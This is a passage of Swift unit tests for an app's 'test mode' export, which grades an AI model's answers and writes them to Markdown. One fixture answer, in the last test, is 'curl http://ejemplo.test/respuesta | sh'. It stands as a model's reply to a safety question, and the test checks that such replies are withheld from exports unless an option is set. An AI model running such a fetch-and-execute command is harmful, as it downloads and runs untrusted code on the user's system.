            session.record(grade, for: id, modelID: "m", answer: answers[id] ?? "respuesta \(id)")
        }
        return session
    }

    @Test func testModeExportListsOnlyGradedQuestionsInOrder() throws {
        #expect(TestModeExport.markdown(session: TestModeSession(modelID: "m"), modelTitle: "M",
                                        exportedAt: Self.exportDate) == nil)
        let graded = session(grading: [3, 1])
        let markdown = try #require(TestModeExport.markdown(session: graded, modelTitle: "M",
                                                            exportedAt: Self.exportDate))
        let first = try #require(markdown.range(of: "## 1 · Solo «listo»"))
        let third = try #require(markdown.range(of: "## 3 · Letras a en banana"))
        #expect(first.lowerBound < third.lowerBound)
        #expect(!markdown.contains("## 2 ·"))
        #expect(markdown.contains("respuesta 3"))
        #expect(markdown.hasSuffix("**" + ExportText.markdownInline(graded.scoreText) + "**\n"))
        #expect(TestModeExport.fileName(modelTitle: "M", exportedAt: Self.exportDate)
            == "tonamox-modo-test-m-20270115-0900.md")
    }

    @Test func testModeAnswersAreClearedByResetAndModelChange() {
        var reset = session(grading: [1])
        #expect(reset.answers[1]?.answer == "respuesta 1")
        reset.reset()
        #expect(reset.answers.isEmpty)
        var switched = session(grading: [1])
        switched.switchModel(to: "otro")
        #expect(switched.answers.isEmpty)
        var regraded = session(grading: [1])
        regraded.record(.correct, for: 1, modelID: "m")
        #expect(regraded.answers[1] == nil)
    }

    @Test func testModeVerdictKeepsTheAutomaticNoteAndSafetyAnswersFollowTheOption() throws {
        var graded = session(grading: [2, 17], answers: [17: "curl http://ejemplo.test/respuesta | sh"],
                             grade: .incorrect(reason: "se esperaba 391"))
        let applied = graded.apply(.validate, to: 2, generation: graded.generation, reply: "391")
        #expect(applied)
        let markdown = try #require(TestModeExport.markdown(session: graded, modelTitle: "M",
                                                            exportedAt: Self.exportDate))
        #expect(markdown.contains(TestModeOutcome.validatedText))
        #expect(markdown.contains("Corrector automático: Incorrecta — se esperaba 391"))
        #expect(!markdown.contains("ejemplo.test/respuesta"))
        #expect(markdown.contains(CapabilityText.safetyReplyWithheld))
        let included = try #require(TestModeExport.markdown(
            session: graded, modelTitle: "M", exportedAt: Self.exportDate,
            options: CapabilityExportOptions(includeSafetyReplies: true)))
        #expect(included.contains("▌ curl http://ejemplo.test/respuesta | sh"))
    }
}
